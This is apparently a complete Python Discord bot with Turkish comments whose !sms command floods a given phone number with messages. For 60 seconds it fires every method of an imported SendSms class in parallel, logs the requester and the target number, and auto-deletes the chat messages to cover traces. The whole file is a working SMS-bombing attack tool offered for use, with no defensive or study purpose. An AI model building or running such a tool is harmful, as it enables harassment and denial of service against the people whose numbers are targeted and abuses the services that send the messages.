import os
from dotenv import load_dotenv
import discord
from discord.ext import commands
import asyncio
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from sms_api import SendSms

load_dotenv()

# --- Config ---
TOKEN = os.getenv("TOKEN")

ALLOWED_CHANNEL_ID = 1513118351872753884
LOG_CHANNEL_ID     = 1513118819919593482
BURST_DURATION     = 60
AUTO_DELETE_DELAY  = 8
MAX_WORKERS        = 18

intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix="!", intents=intents)

# SendSms üzerindeki çağrılabilir API metotlarını topla
api_methods = []
for attr in dir(SendSms):
    if not attr.startswith("__") and callable(getattr(SendSms, attr)):
        api_methods.append(attr)


def _call_api(sms_instance, method_name):
    """Tek bir API çağrısı — thread pool içinde çalışır."""
    try:
        getattr(sms_instance, method_name)()
        return True
    except Exception:
        return False


def _run_burst(phone: str) -> dict:
    """45 saniye boyunca tüm API'leri paralel ateşler. Her tur 9 API aynı anda."""
    sms = SendSms(phone, "")
    start = time.time()
    success = 0
    fail = 0

    with ThreadPoolExecutor(max_workers=MAX_WORKERS) as pool:
        while time.time() - start < BURST_DURATION:
            # her turda tüm API'leri aynı anda fırlat
            futures = {
                pool.submit(_call_api, sms, m): m
                for m in api_methods
            }
            for future in as_completed(futures):
                if time.time() - start >= BURST_DURATION:
                    break
                if future.result():
                    success += 1
                else:
                    fail += 1

    return {"success": success, "fail": fail, "total": success + fail}


@bot.event
async def on_ready():
    print(f"[+] Bot aktif: {bot.user} ({bot.user.id})")
    print(f"[+] Komut kanalı: {ALLOWED_CHANNEL_ID}")
    print(f"[+] Log kanalı:   {LOG_CHANNEL_ID}")


@bot.command(name="sms")
async def sms_command(ctx: commands.Context, numara: str = None):
    # --- kanal kontrolü ---
    if ctx.channel.id != ALLOWED_CHANNEL_ID:
        allowed_channel = bot.get_channel(ALLOWED_CHANNEL_ID)
        mention = allowed_channel.mention if allowed_channel else f"<#{ALLOWED_CHANNEL_ID}>"
        warn = await ctx.send(
            f"⛔ {ctx.author.mention}, bu komutu sadece {mention} kanalında kullanabilirsin!"
        )
        await asyncio.sleep(AUTO_DELETE_DELAY)
        try:
            await ctx.message.delete()
        except discord.errors.NotFound:
            pass
        try:
            await warn.delete()
        except discord.errors.NotFound:
            pass
        return

    # --- numara kontrolü ---
    if numara is None:
        warn = await ctx.send(f"⚠️ {ctx.author.mention}, kullanım: `!sms <numara>` (başında 0 olmadan, 10 haneli)")
        await asyncio.sleep(AUTO_DELETE_DELAY)
        try:
            await ctx.message.delete()
        except discord.errors.NotFound:
            pass
        try:
            await warn.delete()
        except discord.errors.NotFound:
            pass
        return

    # numara validasyonu
    clean = numara.strip()
    if not clean.isdigit() or len(clean) != 10:
        warn = await ctx.send(f"❌ {ctx.author.mention}, geçersiz numara. 10 haneli, başında 0 olmadan yaz.")
        await asyncio.sleep(AUTO_DELETE_DELAY)
        try:
            await ctx.message.delete()
        except discord.errors.NotFound:
            pass
        try:
            await warn.delete()
        except discord.errors.NotFound:
            pass
        return

    # --- başlat bilgisi ---
    status_msg = await ctx.send(
        f"🚀 `{clean}` numarasına **{BURST_DURATION}** saniye boyunca SMS gönderiliyor…"
    )

    # --- burst'ü thread'de çalıştır, event loop'u bloklamadan ---
    loop = asyncio.get_running_loop()
    result = await loop.run_in_executor(None, _run_burst, clean)

    # --- sonuç mesajı ---
    result_msg = await ctx.send(
        f"✅ **Tamamlandı!**\n"
        f"📱 Numara: `{clean}`\n"
        f"📨 Toplam deneme: **{result['total']}**\n"
        f"✔️ Başarılı: **{result['success']}**\n"
        f"❌ Başarısız: **{result['fail']}**"
    )

    # --- log kanalına yaz ---
    log_channel = bot.get_channel(LOG_CHANNEL_ID)
    if log_channel:
        embed = discord.Embed(
            title="📋 SMS Log",
            color=0x2ecc71,
            timestamp=discord.utils.utcnow()
        )
        embed.add_field(name="Kullanıcı", value=f"{ctx.author} ({ctx.author.id})", inline=False)
        embed.add_field(name="Numara", value=f"`{clean}`", inline=True)
        embed.add_field(name="Toplam", value=str(result["total"]), inline=True)
        embed.add_field(name="Başarılı", value=str(result["success"]), inline=True)
        embed.add_field(name="Başarısız", value=str(result["fail"]), inline=True)
        embed.set_footer(text=f"Kanal: #{ctx.channel.name}")
        await log_channel.send(embed=embed)

    # --- auto-delete: kullanıcı mesajı + bot mesajları ---
    await asyncio.sleep(AUTO_DELETE_DELAY)
    for msg in [ctx.message, status_msg, result_msg]:
        try:
            await msg.delete()
        except discord.errors.NotFound:
            pass


bot.run(TOKEN)
